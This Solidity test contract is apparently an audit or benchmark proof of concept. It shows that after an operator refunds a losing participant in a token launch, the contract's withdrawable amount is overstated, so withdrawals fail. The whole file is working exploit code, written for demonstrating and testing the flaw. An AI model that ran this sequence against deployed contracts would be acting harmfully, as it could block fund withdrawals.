// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L11_r1 is ExhibitHarness {
    bytes32 private constant P1 = bytes32("p1");
    bytes32 private constant P2 = bytes32("p2");
    bytes32 private constant U1 = bytes32("u1");
    bytes32 private constant U2 = bytes32("u2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _protocol(address(launch));
        _measureToken(address(currency));
        _attacker(operator);

        _setupLaunchGroup();
        _participate(user1, P1, U1, 1000 * 10 ** launch.tokenDecimals());
        _participate(user2, P2, U2, 1000 * 10 ** launch.tokenDecimals());

        _finalizeWinnerAndRefundLoser();
        _assertWithdrawFails();
    }

    function _participate(address user, bytes32 participationId, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        uint256 currencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);

        vm.startPrank(user);
        currency.approve(address(launch), currencyAmount);
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function _finalizeWinnerAndRefundLoser() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = P1;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        bytes32[] memory losers = new bytes32[](1);
        losers[0] = P2;

        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, losers);
    }

    function _assertWithdrawFails() private {
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 balance = currency.balanceOf(address(launch));

        assertGt(withdrawable, balance, "withdrawable not overstated after refund");

        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable)
        );
        assertFalse(ok, "withdraw should fail due to stale accounting");
    }
}
